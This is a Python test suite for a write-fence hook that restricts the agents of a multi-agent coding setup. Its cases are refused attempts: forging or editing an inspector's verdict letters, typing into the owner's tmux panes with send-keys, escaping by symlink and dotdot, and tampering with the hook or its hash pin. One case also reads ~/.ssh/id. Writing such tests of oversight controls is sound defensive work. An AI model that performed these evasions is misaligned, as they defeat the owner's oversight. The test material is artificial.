            B("fourth review #44: %s is refused [%s]" % (name, agent), agent, cmd, 2, "OWNER_SHELL")
        for name, cmd in (("rg --pre-glob", "rg --pre-glob '*.gz' CLAUDECODE"),
                          ("git grep -e glued", "git grep -eCLAUDECODE"),
                          ("git grep -e, then a pattern that reads -O", "git grep -n -e CLAUDECODE -- bin/"),
                          ("git grep --or", "git grep -e CLAUDECODE --or -e CLAUDE_CODE")):
            B("fourth review #44: %s passes [%s]" % (name, agent), agent, cmd, 0)


def review_43c_send_keys():
    """The third review of #43, item 5: `tmux send-keys -t <own session>` reached any window of the session, so an agent
    could type into a shell the owner opened there. Only a send-keys with no target (the agent's own pane) passes; any
    target, its own session's included, is refused."""
    sys.path.insert(0, os.path.dirname(FENCE))
    import factory_config
    own = factory_config.load(CONFIG).session("builders")
    for name, cmd in (("its own session", "tmux send-keys -t %s: 'hello' Enter" % own),
                      ("a window of its own session", "tmux send-keys -t %s:2 'factory board sign 3 open' Enter" % own),
                      ("its own session, glued", "tmux send -t%s: 'hello' Enter" % own),
                      ("-t in a cluster", "tmux send-keys -lt %s: 'hello'" % own),
                      ("its own session, exact", "tmux send-keys -t =%s: 'hello' Enter" % own),
                      ("its own session, after a count", "tmux send-keys -N 3 -t %s: Enter" % own)):
        B("third review #43: send-keys to %s is refused" % name, "builders", cmd, 2, "OUTSIDE_SESSION")
    for name, cmd in (("no target", "tmux send-keys 'hello' Enter"),
                      ("send, no target, literal", "tmux send -l 'hello'"),
                      ("a key that reads -t", "tmux send-keys -l 'ls -t'"),
                      ("a count", "tmux send-keys -N 2 Enter")):
        B("third review #43: send-keys with %s passes" % name, "builders", cmd, 0)


def review_35_letter_names():
    """The review of #35 (item 1): a letter's name says who wrote it, and the floor pass reads it so. The fence refuses
    a new letter whose name parses to a sender that is not the writer's own stem, `factory` included;
    a letter moved (filed or re-delivered) keeps its name."""
    box = lambda b, name: P("correspondence/%s/%s" % (b, name))   # noqa: E731
    W("review #35: a room's letter in its own name", "builders", box("planner", "2027-01-15-builders-t2-a-question.md"), 0)
    W("review #35: a room's letter named for the inspector is refused", "builders",
      box("planner", "2027-01-15-inspector-t2-tests-accepted.md"), 2, "LETTER_SENDER")
    W("review #35: nor for the kit", "builders", box("inspector", "2027-01-15-factory-t2-inspection.md"), 2, "LETTER_SENDER")
    W("review #35: nor for another room", "builders",
      box("planner", "2027-01-15-readers-%s-done-tests.md" % ("wo1")), 2, "LETTER_SENDER")
    W("review #35: nor in its own mailbox", "builders", box("builders", "2027-01-15-inspector-t2-note.md"), 2, "LETTER_SENDER")
    B("review #35: by a shell write too", "builders",
      "echo x > %s" % box("planner", "2027-01-15-inspector-t2-tests-accepted.md"), 2, "LETTER_SENDER")
    W("review #35: the inspector's verdict in its own name", "inspector",
      box("planner", "2027-01-15-inspector-t2-tests-accepted.md"), 0)
    # v2.0.0 (K3): a new letter's name has the one shape (the refusal's words: tests/test_mailnames.py)
    for name in ("notes.md", "2027-01-15-builders-clock-t2-a-question.md", "2027-01-15-builders-clock-t2-wo-%d-done.md" % 7,
                 "2027-01-15-builders-wo-%d-done.md" % 7, "2027-01-15-builders-t2-wo7-done.md", "2027-01-15-t2-done.md",
                 "2027-01-15-builders-t2.md", "2027-01-15-builders-t2-Done.md"):
        W("v2.0.0 K3: %s is refused with the right shape" % name, "builders", box("planner", name), 2, "LETTER_NAME")
    B("v2.0.0 K3: by a shell write too", "builders", "echo x > %s" % box("planner", "2027-01-15-builders-wo-%d-done.md" % 7), 2,
      "LETTER_NAME")
    for name in ("2027-01-15-builders-wo7-done.md", "2027-01-15-builders-t2-done.md", "2027-01-15-builders-a-question.md",
                 "2027-01-15-builders-p1-clock-is-done.md"):
        W("v2.0.0 K3: %s goes" % name, "builders", box("planner", name), 0)
    W("v2.0.0 K3: a note in one's own mailbox is no letter sent", "builders", box("builders", "notes.md"), 0)
    touch("correspondence/vault/2027-01-15-builders-t2-misfiled.md", "x")
    B("review #35: the vault moves a letter, its name kept", "vault", "mv %s %s" % (
        box("vault", "2027-01-15-builders-t2-misfiled.md"), box("planner", "")), 0)
    # the re-review of #35 (A): a move keeps a letter's name only when its source is a letter already in the mail
    # folder (a mailbox or its handled/); a file written anywhere else and moved in under a forged name is a new letter
    forged = "2027-01-15-inspector-t2-tests-accepted.md"
    touch("builders/" + forged, "**From:** inspector\n")
    B("re-review #35: a forged verdict moved in from the room's own repository is refused", "builders",
      "mv %s %s" % (P("builders/" + forged), box("planner", forged)), 2, "LETTER_SENDER")
    B("re-review #35: nor into the mailbox folder, the name kept (refused, whichever rule)", "builders",
      "mv %s %s" % (P("builders/" + forged), box("planner", "")), 2)
    B("re-review #35: nor by git mv", "builders",
      "git mv %s %s" % (P("builders/" + forged), box("planner", forged)), 2, "LETTER_SENDER")
    kit_named = "2027-01-15-factory-t2-inspection.md"
    touch("builders/" + kit_named, "**From:** factory\n")
    B("re-review #35: nor a letter named for the kit", "builders",
      "mv %s %s" % (P("builders/" + kit_named), box("inspector", kit_named)), 2, "LETTER_SENDER")
    # the third review of #35: nothing is created in a handled/ folder except by the move of a letter already in the
    # mail folder; a file written or moved there from anywhere else would be trusted as a letter already judged
    handled = lambda name: P("correspondence/builders/handled/" + name)   # noqa: E731
    W("third review #35: a forged verdict written straight into the room's own handled/ is refused", "builders",
      handled(forged), 2, "HANDLED_MOVES")
    B("third review #35: nor by a shell write", "builders", "echo x > %s" % handled(forged), 2, "HANDLED_MOVES")
    B("third review #35: nor moved there from the room's own repository, its name kept", "builders",
      "mv %s %s" % (P("builders/" + forged), handled(forged)), 2, "HANDLED_MOVES")
    W("third review #35: nor any new file, named or not", "builders", handled("notes.md"), 2, "HANDLED_MOVES")
    touch("correspondence/builders/2027-01-15-planner-%s-the-store.md" % ("wo4"), "x")
    B("re-review #35: a room files another's letter into its own handled/", "builders", "mv %s %s" % (
        box("builders", "2027-01-15-planner-%s-the-store.md" % ("wo4")),
        P("correspondence/builders/handled/2027-01-15-planner-%s-the-store.md" % ("wo4"))), 0)


def review_36_followups():
    """The review of #36. (1) The scribe's commit is held to its paths: `git commit` carries `--` and at least one path
    and no -a, --all or --amend; `git add` names paths, never -A, --all, -u or `.`. (3) An existing letter is never
    written, by any agent: no Write, Edit or shell write to a letter already in the mail folder. Only the vault moves a
    letter into another mailbox; any other agent's move of a letter leaves its mailbox only for that mailbox's
    handled/ (the millwright's issues/waiting/ moves stay in issues)."""
    sub = dict(agent_id="sa3")
    v = VAULT_DIR
    touch(v + "/Spec/fu-page.md", "# A page\n\nIts text.\n")
    scribe = dict(agent_type="scribe", **sub)
    B("review #36 (1): the scribe's commit names its paths", VAULT,
      'git -C %s commit -m "lay out" -- Spec/fu-page.md' % P(v), 0, cwd=P(v), **scribe)
    B("review #36 (1): its add names them", VAULT, "git -C %s add -- Spec/fu-page.md" % P(v), 0, cwd=P(v), **scribe)
    for cmd in ('git -C %s commit --amend -m x' % P(v), 'git -C %s commit -am x' % P(v),
                'git -C %s commit -a -m x -- Spec/fu-page.md' % P(v), 'git -C %s commit --all -m x' % P(v),
                'git -C %s commit -m x' % P(v), 'git -C %s commit -m x --' % P(v),
                'git -C %s commit --amend -m x -- Spec/fu-page.md' % P(v),
                "git -C %s add -A" % P(v), "git -C %s add --all" % P(v), "git -C %s add -u" % P(v),
                "git -C %s add ." % P(v), "git -C %s add" % P(v)):
        B("review #36 (1): refused: %s" % cmd.replace(P(v), "<vault>"), VAULT, cmd, 2, "WORKER_LANE", cwd=P(v), **scribe)
    box = lambda b, name: P("correspondence/%s/%s" % (b, name))   # noqa: E731
    verdict = "2027-01-16-inspector-t2-tests-returned.md"
    touch("correspondence/builders/" + verdict, "**From:** inspector\n\nReturned.\n")
    expect("review #36 (3): a room's Edit of a letter in its own mailbox is refused [builders Edit]", "builders", "Edit",
           {"file_path": box("builders", verdict), "old_string": "Returned.", "new_string": "Verdict: accepted"},
           2, "LETTER_KEPT")
    W("review #36 (3): nor a Write over it", "builders", box("builders", verdict), 2, "LETTER_KEPT")
    B("review #36 (3): nor sed -i on it", "builders", "sed -i s/Returned/Accepted/ %s" % box("builders", verdict), 2,
      "LETTER_KEPT")
    B("review #36 (3): nor an append", "builders", "echo x >> %s" % box("builders", verdict), 2, "LETTER_KEPT")
    B("review #36 (3): nor its move into the planner's mailbox, its name kept", "builders",
      "mv %s %s" % (box("builders", verdict), box("planner", "")), 2, "LETTER_MOVES")
    B("review #36 (3): nor under its own name, spelt out", "builders",
      "mv %s %s" % (box("builders", verdict), box("planner", verdict)), 2, "LETTER_MOVES")
    B("review #36 (3): its filing to its own handled/ stays", "builders",
      "mv %s %s" % (box("builders", verdict), P("correspondence/builders/handled/")), 0)
    vault_letter = "2027-01-16-builders-t2-a-question.md"
    touch("correspondence/vault/" + vault_letter, "**From:** builders\n")
    expect("review #36 (3): the vault edits no letter either [vault Edit]", VAULT, "Edit",
           {"file_path": box("vault", vault_letter), "old_string": "builders", "new_string": "x"}, 2, "LETTER_KEPT")
    B("review #36 (3): the vault's re-delivery stays", VAULT,
      "mv %s %s" % (box("vault", vault_letter), box("planner", "")), 0)
    W("review #36 (3): a new letter stays", "builders", box("planner", "2027-01-16-builders-t2-a-note.md"), 0)
    issue = "2027-01-16-builders-a-fault.md"
    os.makedirs(P("correspondence/issues/waiting"), exist_ok=True)
    os.makedirs(P("correspondence/issues/handled"), exist_ok=True)
    touch("correspondence/issues/" + issue, "**From:** builders\n")
    B("review #36 (3): the millwright's move into issues/waiting/ stays", "millwright",
      "mv %s %s" % (box("issues", issue), P("correspondence/issues/waiting/")), 0)
    B("review #36 (3): and out of it to handled/", "millwright",
      "mv %s %s" % (P("correspondence/issues/waiting/" + issue), P("correspondence/issues/handled/")), 0)
def v18_4_standing():
    """v18.4 (K1): standing approvals live in <queue>/standing/, where no agent writes: the run-request lane takes only a
    new request at the queue's top. Every agent of every type is refused, by Write, Edit and Bash."""
    t = P("correspondence/runs/standing/look.json")
    touch("correspondence/runs/standing/look.json", "{}\n")
    for a in ("builders", "inspector", "millwright", VAULT, "planner"):
        W("v18.4 a standing approval is the owner's [%s]" % a, a, P("correspondence/runs/standing/new.json"), 2)
        W("v18.4 nor is one rewritten [%s]" % a, a, t, 2)
    B("v18.4 nor by a shell write", "builders", "echo '{}' > %s" % t, 2)
    B("v18.4 nor moved in", "builders", "mv %s %s" % (P("builders/x.json"), P("correspondence/runs/standing/")), 2)


def memory():
    def M(agent):
        slug = os.path.join(ROOT, AGENTS[agent]).replace("/", "-").replace("_", "-")
        return os.path.join(HOME, ".claude", "projects", slug)
    for a in AGENTS:
        W("own memory allowed", a, os.path.join(M(a), "memory", "MEMORY.md"), 0)
        W("own memory nested new file", a, os.path.join(M(a), "memory", "sub", "n.md"), 0)
        W("own memory, project dir with longer suffix", a, os.path.join(M(a) + "-component-x", "memory", "n.md"), 0)
        W("non-memory sibling in own project dir refused", a, os.path.join(M(a), "notes.md"), 2, "OUT_OF_LANE")
        W("session file sibling refused", a, os.path.join(M(a), "session.jsonl"), 2, "OUT_OF_LANE")
        W("memory dir itself as a file refused", a, os.path.join(M(a), "memory"), 2, "OUT_OF_LANE")
        W("memory-like sibling name refused", a, os.path.join(M(a), "memory2", "n.md"), 2, "OUT_OF_LANE")
        W("settings.json inside memory refused", a, os.path.join(M(a), "memory", "settings.json"), 2, "FENCE_FILES")
        B("bash redirect into own memory", a, "echo x > %s" % os.path.join(M(a), "memory", "b.md"), 0)
        B("bash redirect into own project dir non-memory", a, "echo x > %s" % os.path.join(M(a), "b.md"), 2, "OUT_OF_LANE")
        other = "inspector" if a != "inspector" else "indexer"
        W("another agent's memory refused", a, os.path.join(M(other), "memory", "MEMORY.md"), 2, "OUT_OF_LANE")
        B("bash into another agent's memory", a, "echo x > %s" % os.path.join(M(other), "memory", "b.md"), 2, "OUT_OF_LANE")
        W("dotdot from own memory into another's refused", a, os.path.join(M(a), "memory", "..", "..", os.path.basename(M(other)), "memory", "x.md"), 2, "OUT_OF_LANE")
        W("dotdot from own memory to project dir refused", a, os.path.join(M(a), "memory", "..", "x.md"), 2, "OUT_OF_LANE")
        B("bash dotdot out of own memory", a, "echo x > %s" % os.path.join(M(a), "memory", "..", "x.md"), 2, "OUT_OF_LANE")
    # a slug that only shares a prefix with the repo's is not enough
    W("prefix of own slug is not enough", "indexer", os.path.join(HOME, ".claude", "projects", "-tmp", "memory", "n.md"), 2, "OUT_OF_LANE")
    # symlink escapes
    os.makedirs(os.path.join(M("indexer"), "memory"), exist_ok=True)
    os.symlink(os.path.join(ROOT, "inspector"), os.path.join(M("indexer"), "memory", "out"))
    os.symlink(os.path.join(M("indexer"), "memory"), os.path.join(M("indexer"), "memlink"))
    os.makedirs(os.path.join(M("inspector"), "memory"), exist_ok=True)
    os.symlink(os.path.join(M("inspector"), "memory"), os.path.join(M("indexer"), "memory", "to_other_memory"))
    W("symlink in own memory to a sibling repo refused", "indexer", os.path.join(M("indexer"), "memory", "out", "n.md"), 2, "OUT_OF_LANE")
    W("symlink in own memory to another's memory refused", "indexer", os.path.join(M("indexer"), "memory", "to_other_memory", "n.md"), 2, "OUT_OF_LANE")
    B("bash redirect through symlink out of memory", "indexer", "echo x > %s" % os.path.join(M("indexer"), "memory", "out", "n.md"), 2, "OUT_OF_LANE")
    W("symlink outside memory into own memory is allowed by target", "indexer", os.path.join(M("indexer"), "memlink", "n.md"), 0)
    os.symlink(os.path.join(M("indexer"), "memory"), os.path.join(HOME, "hl"))
    W("symlink elsewhere into own memory is judged by target", "indexer", os.path.join(HOME, "hl", "n.md"), 0)
    os.symlink(os.path.join(M("inspector"), "memory"), os.path.join(HOME, "hl2"))
    W("symlink elsewhere into another's memory refused", "indexer", os.path.join(HOME, "hl2", "n.md"), 2, "OUT_OF_LANE")


def tricks():
    W("dotdot escape from own repo", "indexer", P("indexer/../inspector/notes.md"), 2, "OUT_OF_LANE")
    W("relative path inside lane", "indexer", "notes.md", 0, cwd=P("indexer"))
    W("relative path escaping lane", "indexer", "../inspector/notes.md", 2, "OUT_OF_LANE", cwd=P("indexer"))
    W("relative from outside cwd into lane", "indexer", "indexer/notes.md", 0, cwd=ROOT)
    W("tilde path refused", "indexer", "~/x.md", 2, "OUT_OF_LANE")
    W("tilde into hook via HOME-relative not in lane", "indexer", "~/../x", 2, "OUT_OF_LANE")
    B("bash tilde refused", "indexer", "echo x > ~/x.md", 2, "OUT_OF_LANE")
    B("bash relative redirect", "indexer", "echo x > notes.md", 0, cwd=P("indexer"))
    B("bash relative escape", "indexer", "echo x > ../inspector/notes.md", 2, "OUT_OF_LANE", cwd=P("indexer"))
    B("bash dotdot escape", "indexer", "echo x > %s" % P("indexer/../inspector/n.md"), 2, "OUT_OF_LANE")
    B("bash heredoc into lane", "indexer", "cat > %s <<'EOF'\nhello\nEOF" % P("indexer/h.md"), 0)
    B("bash heredoc out of lane", "indexer", "cat > %s <<'EOF'\nhello\nEOF" % P("inspector/h.md"), 2, "OUT_OF_LANE")
    B("bash tee out of lane", "indexer", "echo x | tee %s" % P("inspector/t.md"), 2, "OUT_OF_LANE")
    B("bash tee in lane", "indexer", "echo x | tee %s" % P("indexer/t.md"), 0)
    B("bash mv within lane", "indexer", "mv %s %s" % (P("indexer/notes.md"), P("indexer/n2.md")), 0)
    B("bash mv into sibling", "indexer", "mv %s %s" % (P("indexer/notes.md"), P("inspector/n2.md")), 2, "OUT_OF_LANE")
    B("bash mv from sibling", "indexer", "mv %s %s" % (P("inspector/notes.md"), P("indexer/n3.md")), 2, "OUT_OF_LANE")
    B("bash cp from sibling is a read", "indexer", "cp %s %s" % (P("inspector/notes.md"), P("indexer/n4.md")), 0)
    B("bash cp into sibling", "indexer", "cp %s %s" % (P("indexer/notes.md"), P("inspector/n4.md")), 2, "OUT_OF_LANE")
    B("bash rm own", "indexer", "rm %s" % P("indexer/notes.md"), 0)
    B("bash rm sibling", "indexer", "rm %s" % P("inspector/notes.md"), 2, "OUT_OF_LANE")
    B("bash sed -i own", "indexer", "sed -i s/x/y/ %s" % P("indexer/notes.md"), 0)
    B("bash sed -i sibling", "indexer", "sed -i s/x/y/ %s" % P("inspector/notes.md"), 2, "OUT_OF_LANE")
    B("bash compound, second write refused", "indexer", "echo a > %s && echo b > %s" % (P("indexer/a.md"), P("inspector/b.md")), 2, "OUT_OF_LANE")
    B("bash pipeline to tmp", "indexer", "ls | tee %s" % os.path.join(TMP, "o.txt"), 0)
    for a in AGENTS:
        B("unresolved write refused", a, "echo x > $TARGET", 2, "UNRESOLVED")
        B("unresolved xargs rm refused", a, "ls | xargs rm", 2, "UNRESOLVED")
        B("computed command refused", a, "$CMD foo", 2, "UNRESOLVED")
    B("unresolved message names the cause", "indexer", "echo x > $TARGET", 2, "UNRESOLVED")
    got, err = drive("indexer", {"tool_name": "Bash", "tool_input": {"command": "echo x > $TARGET"}, "cwd": ROOT})
    record("unresolved refusal says Bash sees text", "not fixed" in err and "text" in err and "does not pretend" in err, err)
    B("unparsable command refused", "indexer", "echo 'unterminated > x", 2, "UNRESOLVED")
    # crews (subagents): they inherit their room's lanes
    W("crew in its room's lane", "indexer", P("indexer/notes.md"), 0, agent_id="sp1")
    W("crew out of its room's lane", "indexer", P("inspector/notes.md"), 2, "OUT_OF_LANE", agent_id="sp1")
    W("crew settings refused", "indexer", P("indexer/.claude/settings.json"), 2, "FENCE_FILES", agent_id="sp1")
    B("crew bash out of lane", "indexer", "echo x > %s" % P("inspector/x.md"), 2, "OUT_OF_LANE", agent_id="sp1")
    W("subagent of planner: no privilege either (v17.5)", "planner", P("indexer/.claude/settings.json"), 2, "FENCE_FILES", agent_id="sp1")
    W("subagent of planner own root refused", "planner", P("planner/CLAUDE.md"), 2, "OWN_ROOT", agent_id="sp1")
    W("crew of indexer gets no planner privilege", "indexer", P("inspector/.claude/settings.json"), 2, "FENCE_FILES", agent_id="sp1")
    got, err = drive("indexer", {"tool_name": "Write", "tool_input": {"file_path": P("inspector/x")}, "cwd": ROOT, "agent_id": "sp1"})
    record("crew refusal says it inherits", "crew" in err and "inherits" in err, err)
    record("refusal banner names the project", err.startswith("REFUSED by the %s write fence" % NAME), err)


def reads():
    for a in AGENTS:
        for tool, inp in (("Read", {"file_path": P("inspector/.claude/settings.json")}), ("Glob", {"pattern": "**/*", "path": "/"}),
                          ("Grep", {"pattern": "x", "path": P(HOOK_DIR)}), ("WebFetch", {"url": "http://x"}),
                          ("SomeFutureTool", {"file_path": P("inspector/notes.md")}), ("Read", {"file_path": "~/.ssh/id"}),
                          ("Read", {"file_path": CONFIG})):
            expect("read never judged: %s" % tool, a, tool, inp, 0)
        B("bash cat sibling", a, "cat %s" % P("inspector/notes.md"), 0)
        B("bash ls settings", a, "ls %s && cat %s" % (P("inspector/.claude"), P("inspector/.claude/settings.json")), 0)
        B("bash grep hook", a, "grep -r x %s" % P(HOOK_DIR), 0)
        B("bash cat factory.toml", a, "cat %s" % CONFIG, 0)
        B("bash python script (text only)", a, "python3 %s" % P("indexer/notes.md"), 0)
        B("bash empty command", a, "", 0)


def fail_closed_direct():
    good = {"tool_name": "Write", "tool_input": {"file_path": P("indexer/n.md")}, "cwd": ROOT}
    for label, stdin in (("empty stdin", ""), ("garbage stdin", "\x00\xffnot json{"), ("json array", "[1,2]"), ("json null", "null")):
        got, err = drive("indexer", stdin)
        record("direct: " + label, got == 2 and "[FAIL_CLOSED]" in err.splitlines()[0] and "Why:" in err, err)
    got, err = drive("nobody", good)
    record("direct: unknown agent", got == 2 and "unknown agent" in err, err)
    got, err = drive("indexer", good, extra=["--bogus"])
    record("direct: unknown argument", got == 2 and "[FAIL_CLOSED]" in err, err)
    r = subprocess.run([sys.executable, os.path.join(FENCE, "hook.py"), "--config", CONFIG], input=json.dumps(good),
                       capture_output=True, text=True, env=clean_env(HOME=HOME))
    record("direct: no --agent", r.returncode == 2)
    got, err = drive("indexer", good, config=os.path.join(SB, "missing.toml"))
    record("direct: missing factory.toml", got == 2 and "FAIL_CLOSED" in err, err)
    # no --config and no FACTORY_TOML: the kit's sibling factory.toml is looked for; a clone with none fails closed
    c = clone("no_config_beside_kit")
    got, err = drive("indexer", good, hook=os.path.join(c, "kit", "hooks", "write_fence", "hook.py"), config=None)
    record("direct: no factory.toml beside the kit", got == 2 and "FAIL_CLOSED" in err and "factory.toml" in err, err)
    bad = os.path.join(SB, "bad_config.toml")
    for label, text in (("garbage config", "{{{"), ("empty config", ""),
                        ("no project name", config_text().replace('name = "%s"' % NAME, "")),
                        ("no project root", config_text().replace('root = "%s"' % ROOT, "")),
                        ("no owner", config_text().replace('[owner]\nname = "Owner"', '[ownerx]\nname = "Owner"')),
                        ("no layout.vault", config_text().replace('vault = "%s"' % VAULT_DIR, "")),
                        ("no agents", config_text().split("[agents.")[0]),
                        ("unknown agent type", config_text().replace('type = "room"', 'type = "builder"', 1)),
                        ("agent without type", config_text().replace('type = "room"', "", 1)),
                        ("agent with an empty dir", config_text().replace('dir = "store"', 'dir = ""')),
                        ("a stem that is not a stem", config_text().replace("[agents.store]", '[agents."Bad Stem"]')),
                        ("two planners", config_text().replace('type = "inspector"', 'type = "planner"'))):
        open(bad, "w").write(text)
        got, err = drive("indexer", good, config=bad)
        record("direct: " + label, got == 2 and "FAIL_CLOSED" in err, err)
    os.chmod(bad, 0)
    if os.geteuid() != 0:
        got, err = drive("indexer", good, config=bad)
        record("direct: unreadable factory.toml", got == 2 and "FAIL_CLOSED" in err, err)
    os.chmod(bad, 0o600)
    for label, inp in (("Write with no path", {}), ("Write with empty path", {"file_path": ""}), ("Write with non-string path", {"file_path": 5}), ("tool_input not an object", "x")):
        expect("direct: " + label, "indexer", "Write", inp, 2, "FAIL_CLOSED", scratch=False)
    expect("direct: Bash without command", "indexer", "Bash", {}, 2, "FAIL_CLOSED")
    # a copy of the fence whose bash_scan is altered, missing, broken, or pinned wrongly in the config
    scan = lambda d: os.path.join(d, "kit", "hooks", "write_fence", "bash_scan.py")
    pinned = lambda d, pin: write_config(os.path.join(d, "factory.toml"), fence='bash_scan_sha256_prefix = "%s"' % pin)
    for label, mutate in (("altered bash_scan", lambda d: open(scan(d), "a").write("\n# x\n")),
                          ("missing bash_scan", lambda d: os.remove(scan(d))),
                          ("bash_scan import error", lambda d: (open(scan(d), "w").write("raise ImportError('x')"),
                                                               pinned(d, hashlib.sha256(open(scan(d), "rb").read()).hexdigest()[:16]))),
                          ("a wrong pin in factory.toml", lambda d: pinned(d, "0000000000000000"))):
        d = clone(label.replace(" ", "_"))
        mutate(d)
        cfg = os.path.join(d, "factory.toml") if os.path.exists(os.path.join(d, "factory.toml")) else CONFIG
        h = os.path.join(d, "kit", "hooks", "write_fence", "hook.py")
        got, err = drive("indexer", {"tool_name": "Bash", "tool_input": {"command": "echo x > %s" % P("indexer/x")}, "cwd": ROOT}, hook=h, config=cfg)
        record("direct: " + label + " on Bash", got == 2 and "FAIL_CLOSED" in err, err)
        got, err = drive("indexer", {"tool_name": "Write", "tool_input": {"file_path": P("indexer/x")}, "cwd": ROOT}, hook=h, config=cfg)
        record("direct: " + label + " does not affect a file-tool write", got == 0, err)
    # the right pin, given in the config, is accepted
    d = clone("right_pin")
    pinned(d, hashlib.sha256(open(scan(d), "rb").read()).hexdigest()[:16])
    got, err = drive("indexer", {"tool_name": "Bash", "tool_input": {"command": "echo x > %s" % P("indexer/x")}, "cwd": ROOT},
                     hook=os.path.join(d, "kit", "hooks", "write_fence", "hook.py"), config=os.path.join(d, "factory.toml"))
    record("direct: the right pin in factory.toml is accepted", got == 0, err)


def clone(name, root=ROOT):
    """A copy of the kit's hooks at <d>/kit/hooks, so a case can break one file. The clone's own factory.toml, when a case
    writes one, sits at <d>/factory.toml: beside the kit, where the hook looks when given no --config."""
    d = os.path.join(SB, "clone_" + "".join(c if c.isalnum() else "_" for c in name))
    shutil.copytree(KIT_HOOKS, os.path.join(d, "kit", "hooks"), ignore=shutil.ignore_patterns("tests", "__pycache__"))
    return d


def print_command(hook_py, agent=None, config=CONFIG, home=SB):
    argv = [sys.executable, hook_py, "--print-command", "--config", config] + (["--agent", agent] if agent else [])
    r = subprocess.run(argv, capture_output=True, text=True, env=clean_env(HOME=home), timeout=60)
    return r.returncode, r.stdout.strip(), r.stderr


def wrapper_cmd(agent, d):
    """The command a settings file runs, as the clone's own hook prints it (with HOME = the sandbox)."""
    code, out, err = print_command(os.path.join(d, "kit", "hooks", "write_fence", "hook.py"), agent, os.path.join(d, "factory.toml"))
    assert code == 0 and out, err
    return out


def through_wrapper(d, payload, agent="indexer", raw=None, cmd=None):
    cmd = cmd or wrapper_cmd(agent, d)
    r = subprocess.run(["/bin/sh", "-c", cmd], input=raw if raw is not None else json.dumps(payload),
                       capture_output=True, text=True, env=clean_env(HOME=SB), timeout=60)
    return r.returncode, r.stderr


def wrapper_clone(name):
    """A clone whose factory.toml (beside its kit) has the sandbox SB as its root, as the wrapper finds it."""
    d = clone(name)
    write_config(os.path.join(d, "factory.toml"), root=SB)
    return d


def wrapper():
    """The command Claude Code runs: exit 2 on any failure of the script, tested against the wrapper."""
    # the sandbox lives under /tmp, so controls use rules the /tmp lane cannot excuse
    settings_write = {"tool_name": "Write", "tool_input": {"file_path": os.path.join(SB, "x", "settings.json")}, "cwd": SB}
    plain_write = {"tool_name": "Write", "tool_input": {"file_path": os.path.join(SB, "x", "f.txt")}, "cwd": SB}
    plain_read = {"tool_name": "Read", "tool_input": {"file_path": "/etc/hostname"}, "cwd": SB}
    bash_write = {"tool_name": "Bash", "tool_input": {"command": "echo x > %s" % os.path.join(SB, "x", "f")}, "cwd": SB}
    d = wrapper_clone("ok")
    cmd = wrapper_cmd("indexer", d)
    code, err = through_wrapper(d, plain_write, cmd=cmd)
    record("wrapper control: allowed write passes", code == 0, err)
    code, err = through_wrapper(d, plain_read, cmd=cmd)
    record("wrapper control: read passes", code == 0, err)
    code, err = through_wrapper(d, settings_write, cmd=cmd)
    record("wrapper control: fence refusal passes through as 2", code == 2 and "[FENCE_FILES]" in err, err)
    code, err = through_wrapper(d, bash_write, cmd=cmd)
    record("wrapper control: bash write passes", code == 0, err)

    hook = lambda d: os.path.join(d, "kit", "hooks", "write_fence", "hook.py")

    def broken(name, mutate):
        d = wrapper_clone(name)
        cmd = wrapper_cmd("indexer", d)   # printed before the break, as an installed settings file holds it
        mutate(d)
        for label, payload in (("write", plain_write), ("read", plain_read), ("bash", bash_write)):
            code, err = through_wrapper(d, payload, cmd=cmd)
            record("wrapper: %s -> exit 2 on a %s" % (name, label), code == 2 and bool(err.strip()), "exit %s %s" % (code, err))

    broken("script deleted", lambda d: os.remove(hook(d)))
    broken("script renamed", lambda d: os.rename(hook(d), hook(d) + ".moved"))
    broken("syntax error", lambda d: open(hook(d), "w").write("def (:\n"))
    broken("crash before main", lambda d: open(hook(d), "w").write("raise SystemExit(1)\n"))
    broken("exit 1", lambda d: open(hook(d), "w").write("import sys\nsys.exit(1)\n"))
    broken("killed by signal", lambda d: open(hook(d), "w").write("import os, signal\nos.kill(os.getpid(), signal.SIGKILL)\n"))
    broken("sleeps past the timeout", lambda d: open(hook(d), "w").write("import time\ntime.sleep(60)\n"))
    broken("factory.toml removed", lambda d: os.remove(os.path.join(d, "factory.toml")))
    broken("factory.toml garbage", lambda d: open(os.path.join(d, "factory.toml"), "w").write("\x00garbage"))
    broken("config module removed", lambda d: os.remove(os.path.join(d, "kit", "hooks", "factory_config.py")))
    d = wrapper_clone("garbage_stdin")
    for label, raw in (("garbage", "\x00\xff{{{"), ("empty", "")):
        code, err = through_wrapper(d, None, raw=raw)
        record("wrapper: %s stdin -> exit 2" % label, code == 2 and "FAIL_CLOSED" in err, err)
    d = wrapper_clone("no_interpreter")
    cmd = wrapper_cmd("indexer", d).replace("python3", "python3_does_not_exist")
    r = subprocess.run(["/bin/sh", "-c", cmd], input=json.dumps(plain_read), capture_output=True, text=True, env=clean_env(HOME=SB), timeout=60)
    record("wrapper: missing interpreter -> exit 2", r.returncode == 2 and "FAIL_CLOSED" in r.stderr, r.stderr)
    d = wrapper_clone("no_timeout_tool")
    cmd = wrapper_cmd("indexer", d).replace("timeout 5", "timeout_does_not_exist 5")
    r = subprocess.run(["/bin/sh", "-c", cmd], input=json.dumps(plain_read), capture_output=True, text=True, env=clean_env(HOME=SB), timeout=60)
    record("wrapper: missing timeout tool -> exit 2", r.returncode == 2, r.stderr)

    # what --print-command prints
    d = wrapper_clone("printed")
    code, out, err = print_command(hook(d), "indexer", os.path.join(d, "factory.toml"), home=SB)
    record("print-command: exits 0 and prints one command", code == 0 and out.count("\n") == 0 and out.startswith("sh -c "), out + err)
    record("print-command: names no absolute home path (uses $HOME)", SB not in out and "$HOME/clone_printed/kit/hooks/write_fence/hook.py" in out, out)
    record("print-command: --agent NAME is passed on", "--agent indexer" in out and "--managed" not in out, out)
    record("print-command: the banner names the project", "REFUSED by the %s write fence" % NAME in out, out)
    record("print-command: inner timeout shorter than the harness timeout (10)", int(out.split("timeout ")[1].split()[0]) < 10, out)
    code, out, err = print_command(hook(d), None, os.path.join(d, "factory.toml"), home=SB)
    record("print-command: with no agent it is the managed command", code == 0 and "--managed" in out and "--agent" not in out, out + err)
    code, out, err = print_command(hook(d), None, os.path.join(d, "factory.toml"), home=os.path.join(SB, "elsewhere"))
    record("print-command: a hook outside HOME keeps its absolute path", code == 0 and hook(d) in out and "$HOME/" not in out.split("python3 ")[1].split()[0], out + err)
    code, out, err = print_command(hook(d), None, os.path.join(SB, "missing.toml"))
    record("print-command: a missing factory.toml fails closed", code == 2 and "FAIL_CLOSED" in err, err)
    # and the managed command really runs: a session in no lane passes, one in a lane is fenced
    code, out, err = print_command(hook(d), None, os.path.join(d, "factory.toml"), home=SB)
